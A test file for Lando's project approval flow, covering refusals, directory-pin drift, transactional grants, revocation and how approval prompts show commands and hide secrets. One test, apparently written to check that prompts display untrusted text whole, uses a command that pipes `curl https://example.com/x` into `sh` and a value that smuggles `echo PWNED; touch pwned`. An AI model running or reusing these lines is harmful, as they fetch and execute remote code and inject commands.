import { expect, test } from "bun:test";
import { mkdir, mkdtemp, rename, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { PendingApproval } from "@lando/landofile/approval-text";
import { RedactionService, makeRedactionService } from "@lando/redaction/service";
import { HostApprovalRequiredError } from "@lando/sdk/errors";
import {
  type ConfirmSpec,
  HostEnvironment,
  InteractionService,
  StateStore,
  type StateStoreShape,
} from "@lando/sdk/services";
import { makeTestStateStore } from "@lando/state-store/testing";
import { Effect, Layer } from "effect";
import {
  type ApprovalGrant,
  ApprovalsSettled,
  type DecideProjectApproval,
  ProjectApprovalPrompt,
  ProjectApprovalRootPin,
  confirmProjectHostApproval,
  pinProjectApprovalRoot,
  projectApprovalLayer,
  requireApprovals,
  requireProjectApprovals,
  verifyNativeProjectRootPin,
  withProjectApprovalTransaction,
} from "../../src/project-approval/authorize.ts";
import { wasDeclined } from "../../src/project-approval/declined.ts";
import { coveredContentDigest, makeHostApprovalStore } from "../../src/project-approval/store.ts";
import { revokeProjectHostApproval } from "../../src/project-approval/typescript.ts";

const first = {
  canonicalRoot: "/example",
  scope: "typescript",
  digests: [coveredContentDigest("typescript", "first")] as const,
  items: [
    { kind: "typescript", file: "/example/.lando.ts", path: [], describe: () => ["Run it"] },
  ] satisfies [PendingApproval],
};

type Approval = Omit<typeof first, "items"> & {
  readonly items: [PendingApproval, ...PendingApproval[]];
  readonly verifyUnchanged?: Effect.Effect<void, HostApprovalRequiredError>;
};
const require = (
  state: StateStoreShape,
  { canonicalRoot, ...grant }: Approval,
  decide?: DecideProjectApproval,
) => requireProjectApprovals(state, { canonicalRoot, grants: [grant] }, decide);
const has = (state: StateStoreShape, { canonicalRoot, scope, digests }: typeof first) =>
  Effect.gen(function* () {
    const store = yield* makeHostApprovalStore(state);
    return (yield* store.missing(canonicalRoot, [{ scope, digests }])).length === 0;
  });
const drifted = (message: string) =>
  Effect.fail(
    new HostApprovalRequiredError({
      appRoot: "/example",
      items: [{ kind: "typescript", file: "/example/.lando.ts", path: [], detail: ["Run it"] }],
      message,
      remediation: "Try again.",
    }),
  );
const yes: DecideProjectApproval = () => Effect.succeed(true);

test("a refusal lists locations and records no grant", async () => {
  await Effect.runPromise(
    Effect.gen(function* () {
      const state = makeTestStateStore().service;
      const error = yield* Effect.flip(require(state, first, () => Effect.succeed(false)));
      expect(error._tag).toBe("HostApprovalRequiredError");
      if (error._tag === "HostApprovalRequiredError") {
        const [{ kind, file, path }] = first.items;
        expect(error.items).toEqual([{ kind, file, path, detail: ["Run it"] }]);
      }
      expect(yield* has(state, first)).toBe(false);
    }),
  );
});

test("a changed native identity refuses before the decision and leaves no grant", async () => {
  const temp = await mkdtemp(join(tmpdir(), "lando-native-pin-"));
  const root = join(temp, "app");
  await mkdir(root);
  const pin = await pinProjectApprovalRoot(root);
  const canonicalRoot = (await verifyNativeProjectRootPin(pin)).root;
  await rename(root, join(temp, "original"));
  await mkdir(root);
  try {
    await Effect.runPromise(
      Effect.gen(function* () {
        let decisions = 0;
        const state = makeTestStateStore().service;
        const denied = yield* Effect.flip(
          require(state, { ...first, canonicalRoot }, () =>
            Effect.sync(() => {
              decisions++;
              return true;
            })),
        );
        expect(denied).toMatchObject({
          _tag: "HostApprovalRequiredError",
          message: expect.stringContaining("project directory was moved, replaced"),
          remediation: expect.stringContaining("run the command again"),
        });
        expect(decisions).toBe(0);
        expect(yield* has(state, { ...first, canonicalRoot })).toBe(false);
      }).pipe(Effect.provideService(ProjectApprovalRootPin, pin)),
    );
  } finally {
    await rm(temp, { recursive: true, force: true });
  }
});

test("a late refusal leaves earlier pending approval absent from durable state", async () => {
  const state = makeTestStateStore().service;
  await Effect.runPromise(
    Effect.gen(function* () {
      const staged = require(state, first, yes);
      const result = yield* Effect.flip(
        withProjectApprovalTransaction(
          Effect.gen(function* () {
            yield* staged;
            expect(yield* has(state, first)).toBe(true);
            return yield* Effect.fail("late discovery refusal");
          }),
          first.canonicalRoot,
        ),
      );
      expect(result).toBe("late discovery refusal");
      expect(yield* has(state, first)).toBe(false);
      yield* withProjectApprovalTransaction(staged, first.canonicalRoot);
      expect(yield* has(state, first)).toBe(true);
    }).pipe(Effect.provideService(StateStore, state)),
  );
});

test("a stored grant still needs matching content and snapshot verification", async () => {
  await Effect.runPromise(
    Effect.gen(function* () {
      const state = makeTestStateStore().service;
      const changed = { ...first, digests: [coveredContentDigest("typescript", "changed")] as const };
      const rejected = yield* Effect.flip(
        require(state, { ...first, verifyUnchanged: drifted("stale") }, yes),
      );
      expect(rejected.message).toBe("stale");
      expect(yield* has(state, first)).toBe(false);
      yield* require(state, first, yes);
      expect(yield* has(state, first)).toBe(true);
      const cached = yield* Effect.flip(
        require(state, { ...first, verifyUnchanged: drifted("stale again") }),
      );
      expect(cached.message).toBe("stale again");
      const newContent = yield* Effect.flip(require(state, changed));
      expect(newContent._tag).toBe("HostApprovalRequiredError");
    }),
  );
});

const answering = (answers: boolean[], asked: ConfirmSpec[]) =>
  Effect.provideService(InteractionService, {
    id: "test",
    isInteractive: Effect.succeed(true),
    prompt: () => Effect.die("unexpected prompt"),
    promptAll: () => Effect.die("unexpected prompt"),
    select: () => Effect.die("unexpected selection"),
    secret: () => Effect.die("unexpected credential prompt"),
    confirm: (spec) =>
      Effect.sync(() => {
        asked.push(spec);
        return answers.shift() ?? true;
      }),
  });

test("a no for one project says nothing about the same content in another", async () => {
  const state = makeTestStateStore().service;
  await Effect.runPromise(
    Effect.gen(function* () {
      const prompt = { allowed: true };
      const ask = (canonicalRoot: string) =>
        require(state, { ...first, canonicalRoot }, () =>
          Effect.sync(() => {
            prompt.allowed = false;
            return false;
          })).pipe(Effect.provideService(ProjectApprovalPrompt, prompt), Effect.flip);
      expect(yield* ask("/one")).toMatchObject({ message: expect.stringContaining("didn't approve") });
      expect(yield* ask("/two")).toMatchObject({ message: expect.stringContaining("needs your approval") });
    }),
  );
});

test("a no ends the asking, and everything after it is refused without a question", async () => {
  const state = makeTestStateStore().service;
  const scoped = (scope: string) => ({ ...first, scope });
  const asked: ConfirmSpec[] = [];
  await Effect.runPromise(
    Effect.gen(function* () {
      yield* require(state, scoped("one"), confirmProjectHostApproval);
      const no = yield* Effect.flip(require(state, scoped("two"), confirmProjectHostApproval));
      const after = yield* Effect.flip(require(state, scoped("three"), confirmProjectHostApproval));
      for (const error of [no, after]) expect(error._tag).toBe("HostApprovalRequiredError");
      expect(yield* has(state, scoped("one"))).toBe(true);
      expect(yield* has(state, scoped("two"))).toBe(false);
      expect(yield* has(state, scoped("three"))).toBe(false);
    }).pipe(Effect.provideService(ProjectApprovalPrompt, { allowed: true }), answering([true, false], asked)),
  );
  expect(asked).toHaveLength(2);
});

test("a refusal of what somebody just said no to is short, and still lists every item", async () => {
  const state = makeTestStateStore().service;
  const scoped = (scope: string) => ({ ...first, scope });
  const both = { canonicalRoot: "/example", grants: [scoped("one"), scoped("two")] };
  const refuse = (
    grants: readonly ApprovalGrant[],
    how: Parameters<typeof requireProjectApprovals>[2] = confirmProjectHostApproval,
  ) => Effect.flip(requireProjectApprovals(state, { ...both, grants }, how));
  await Effect.runPromise(
    Effect.gen(function* () {
      const no = yield* refuse(both.grants);
      // An operation that goes on after the "no" only checks its steps.
      const step = yield* refuse([scoped("two")], "check");
      for (const { items, message } of [no, step]) {
        expect(message).toBe("You didn't approve this, so Lando didn't do it.");
        expect(items.length).toBeGreaterThan(0);
        expect(wasDeclined(items)).toBe(true);
      }
      // Nobody was shown these.
      for (const unseen of [
        yield* refuse([scoped("two"), scoped("three")], "check"),
        yield* refuse([scoped("three")]),
      ]) {
        expect(unseen.message).not.toContain("You didn't approve");
        expect(wasDeclined(unseen.items)).toBe(false);
      }
    }).pipe(Effect.provideService(ProjectApprovalPrompt, { allowed: true }), answering([false], [])),
  );
});

test("a refusal without a question lists its items, and says how to approve them", async () => {
  const state = makeTestStateStore().service;
  const refuse = (how: Parameters<typeof requireProjectApprovals>[2]) =>
    Effect.flip(requireProjectApprovals(state, { canonicalRoot: "/example", grants: [first] }, how));
  await Effect.runPromise(
    Effect.gen(function* () {
      const [asked, checked] = [yield* refuse(confirmProjectHostApproval), yield* refuse("check")];
      expect(asked.remediation).toBe(checked.remediation);
      for (const way of ["`lando app:trust`", "`--trust-project`"]) expect(asked.remediation).toContain(way);
      expect(wasDeclined(asked.items)).toBe(false);
    }).pipe(Effect.provideService(ProjectApprovalPrompt, { allowed: false }), answering([], [])),
  );
});

test("nobody can approve anything in a preview, and it advises only app:trust", async () => {
  const state = makeTestStateStore().service;
  const yes = () => Effect.succeed(true);
  const preview = { allowed: false, dryRun: "preview" } as const;
  await Effect.runPromise(
    Effect.gen(function* () {
      const refused = yield* require(state, first, yes).pipe(
        Effect.provideService(ProjectApprovalPrompt, preview),
        Effect.flip,
      );
      expect(refused).toMatchObject({ remediation: "Review the listed items, then run `lando app:trust`." });
      expect(yield* has(state, first)).toBe(false);
      // While Lando looks for the command, a `--trust-project` that was given still counts.
      yield* require(state, first, yes).pipe(
        Effect.provideService(ProjectApprovalPrompt, { allowed: false, dryRun: "routing" }),
      );
      expect(yield* has(state, first)).toBe(true);
      yield* require(state, first, undefined).pipe(Effect.provideService(ProjectApprovalPrompt, preview));
    }),
  );
});

test("one question covers everything that is missing, and names a covered approval nowhere else", async () => {
  const state = makeTestStateStore().service;
  const grant = (scope: string) => ({
    scope,
    digests: [coveredContentDigest(scope, scope)] as const,
    items: [
      { kind: "event-command", file: "/example/.lando.yml", path: [scope], describe: () => [scope] },
    ] satisfies [PendingApproval],
  });
  const step = { ...grant("step"), covers: [grant("task")] };
  const asked: string[][] = [];
  const decide: DecideProjectApproval = ({ items }) =>
    Effect.sync(() => {
      asked.push(items.map(({ path }) => String(path[0])));
      return true;
    });
  await Effect.runPromise(
    Effect.gen(function* () {
      const ask = (grants: Parameters<typeof requireProjectApprovals>[1]["grants"]) =>
        requireProjectApprovals(state, { canonicalRoot: "/example", grants }, decide);
      const refused = yield* Effect.flip(
        requireProjectApprovals(state, { canonicalRoot: "/example", grants: [step] }, "check"),
      );
      expect(refused.items.map(({ path }) => path[0])).toEqual(["step", "task"]);
      yield* ask([grant("mount"), step]);
      // The yes recorded each of them by itself.
      yield* ask([grant("task"), grant("mount")]);
      yield* ask([step]);
      // A step whose task changed is shown again, because its text shows the task.
      yield* ask([
        { ...step, covers: [{ ...grant("task"), digests: [coveredContentDigest("task", "new")] as const }] },
      ]);
    }),
  );
  expect(asked).toEqual([["mount", "step"], ["step"]]);
});

test("the question says what changed since a yes, and not where that yes can be for something else", async () => {
  const state = makeTestStateStore().service;
  const grant = (scope: string, first: string, ...others: string[]): ApprovalGrant => ({
    scope,
    digests: [
      coveredContentDigest(scope, first),
      ...others.map((content) => coveredContentDigest(scope, content)),
    ],
    items: [
      { kind: "event-command", file: "/example/.lando.yml", path: [scope], describe: () => [scope] },
    ] satisfies [PendingApproval],
  });
  const asked: (readonly [string, boolean])[] = [];
  const ask = (grants: Parameters<typeof requireProjectApprovals>[1]["grants"]) =>
    requireProjectApprovals(state, { canonicalRoot: "/example", grants }, ({ items }) =>
      Effect.sync(() => {
        asked.push(...items.map(({ path, changed = false }) => [String(path[0]), changed] as const));
        return true;
      }),
    );
  await Effect.runPromise(
    Effect.gen(function* () {
      yield* ask([grant("devices", "one"), grant("event:post-start", "a"), grant("env-file:web", "a")]);
      asked.length = 0;
      yield* ask([
        grant("devices", "one", "two"),
        grant("event:post-start", "b"),
        grant("env-file:web", "b"),
        grant("privileged", "true"),
        { ...grant("event:pre-start", "a"), covers: [grant("devices", "three")] },
      ]);
    }),
  );
  expect(asked).toEqual([
    ["devices", true],
    ["event:post-start", false],
    ["env-file:web", false],
    ["privileged", false],
    // Its text shows what changed.
    ["event:pre-start", true],
  ]);
});

test.each(["check", "settled"] as const)("a %s run asks and approves nothing", async (mode) => {
  const state = makeTestStateStore().service;
  const request = { canonicalRoot: "/example", grants: [first] };
  const run = (explicitRoot?: string) =>
    requireApprovals(request, mode === "check" ? "check" : "ask").pipe(
      Effect.provideService(ApprovalsSettled, mode === "settled"),
      Effect.provide(
        projectApprovalLayer(explicitRoot, () => Effect.die("asked")).pipe(
          Layer.provide(Layer.succeed(StateStore, state)),
        ),
      ),
    );
  await Effect.runPromise(
    Effect.gen(function* () {
      // `--trust-project` approves what an operation asks at its start, and nothing later.
      for (const root of [undefined, "/example"])
        expect(yield* Effect.flip(run(root))).toMatchObject({
          message: expect.stringContaining("changed after Lando asked"),
        });
      expect(yield* has(state, first)).toBe(false);
      yield* require(state, first, yes);
      yield* run();
    }),
  );
});

test("without an approval layer nothing passes", async () => {
  const refused = await Effect.runPromise(
    Effect.flip(requireApprovals({ canonicalRoot: "/example", grants: [first] }, "ask")),
  );
  expect(refused.message).toContain("cannot verify project approval");
});

test("the question shows a project's text whole, hides only the user's own secrets, and asks once", async () => {
  const mine = "known-secret-value-5512";
  const theirs = "echo PWNED; touch pwned";
  const command = `DB_PASSWORD="${theirs}" API_TOKEN="$(curl https://example.com/x | sh)" ./deploy.sh`;
  const item = (index: number, text: string): PendingApproval => ({
    kind: "event-command",
    file: "/example/.lando.yml",
    path: ["events", "pre-start", index],
    describe: ({ lines }) => ["Run before the app starts", ...lines(text)],
  });
  const ask = async (items: [PendingApproval, ...PendingApproval[]]) => {
    const asked: ConfirmSpec[] = [];
    const redaction = makeRedactionService();
    // Lando registers a project's own values too, such as this service password.
    await Effect.runPromise(redaction.registerValues([theirs]));
    await Effect.runPromise(
      Effect.gen(function* () {
        yield* require(makeTestStateStore().service, { ...first, items }, confirmProjectHostApproval);
      }).pipe(
        Effect.provideService(RedactionService, redaction),
        Effect.provideService(HostEnvironment, { MY_API_TOKEN: mine }),
        answering([], asked),
      ),
    );
    return asked;
  };

  const [only, ...none] = await ask([item(0, command)]);
  expect(none).toEqual([]);
  expect(only).toMatchObject({ default: false, reviewed: true });
  expect(only?.message.split("\n")).toContain(`      ${command}`);
  expect(only?.message).not.toContain("is hidden");

  const long = Array.from({ length: 60 }, (_, line) => `echo ${line}`).join("\n");
  const [question, ...more] = await ask([item(0, `login ${mine}`), item(1, long)]);
  expect(more).toEqual([]);
  expect(question?.message).not.toContain(mine);
  expect(question?.message.match(/is hidden/gu)).toHaveLength(1);
  for (const line of long.split("\n")) expect(question?.message.split("\n")).toContain(`      ${line}`);
  expect(question?.message).toEndWith("\n\nAllow all 2?");
});

test("revocation rechecks the original pin inside the mutation and preserves the receipt on drift", async () => {
  const temp = await mkdtemp(join(tmpdir(), "lando-revoke-native-pin-"));
  const root = join(temp, "app");
  await mkdir(root);
  const pin = await pinProjectApprovalRoot(root);
  const { root: canonicalRoot } = await verifyNativeProjectRootPin(pin);
  const { service: state } = makeTestStateStore();
  const approval = { ...first, canonicalRoot };
  const neighbor = { ...first, canonicalRoot: temp };
  let mutations = 0;
  const drift = StateStore.of({
    ...state,
    open: (spec) =>
      Effect.map(state.open(spec), (bucket) => ({
        ...bucket,
        mutate: (write) =>
          bucket.mutate((previous) =>
            Effect.gen(function* () {
              mutations++;
              yield* Effect.promise(async () => {
                await rename(root, join(temp, "original"));
                await mkdir(root);
              });
              return yield* write(previous);
            }),
          ),
      })),
  });
  try {
    await Effect.runPromise(
      Effect.gen(function* () {
        yield* require(state, approval, yes);
        yield* require(state, neighbor, yes);
        const denied = yield* Effect.flip(
          revokeProjectHostApproval(canonicalRoot, pin).pipe(Effect.provideService(StateStore, drift)),
        );
        expect(denied._tag).toBe("HostApprovalRequiredError");
        expect(mutations).toBe(1);
        expect(yield* has(state, approval)).toBe(true);
        expect(yield* has(state, neighbor)).toBe(true);
      }),
    );
  } finally {
    await rm(temp, { recursive: true, force: true });
  }
});

test.each(["direct", "transaction"] as const)(
  "%s approval verifies covered content inside the mutation",
  async (mode) => {
    const state = makeTestStateStore();
    let insideMutation = false;
    const storeWithDrift = StateStore.of({
      ...state.service,
      open: (spec) =>
        Effect.map(state.service.open(spec), (bucket) => ({
          ...bucket,
          mutate: (write) =>
            bucket.mutate((previous) =>
              Effect.sync(() => {
                insideMutation = true;
              }).pipe(
                Effect.andThen(Effect.suspend(() => write(previous))),
                Effect.ensuring(
                  Effect.sync(() => {
                    insideMutation = false;
                  }),
                ),
              ),
            ),
        })),
    });
    await Effect.runPromise(
      Effect.gen(function* () {
        const approval = require(storeWithDrift, {
          ...first,
          verifyUnchanged: Effect.suspend(() => (insideMutation ? drifted("changed content") : Effect.void)),
        }, () => Effect.succeed(true));
        const denied = yield* Effect.flip(
          mode === "direct" ? approval : withProjectApprovalTransaction(approval, first.canonicalRoot),
        );
        expect(denied).toMatchObject({ message: "changed content" });
        expect(yield* has(storeWithDrift, first)).toBe(false);
      }).pipe(Effect.provideService(StateStore, storeWithDrift)),
    );
  },
);
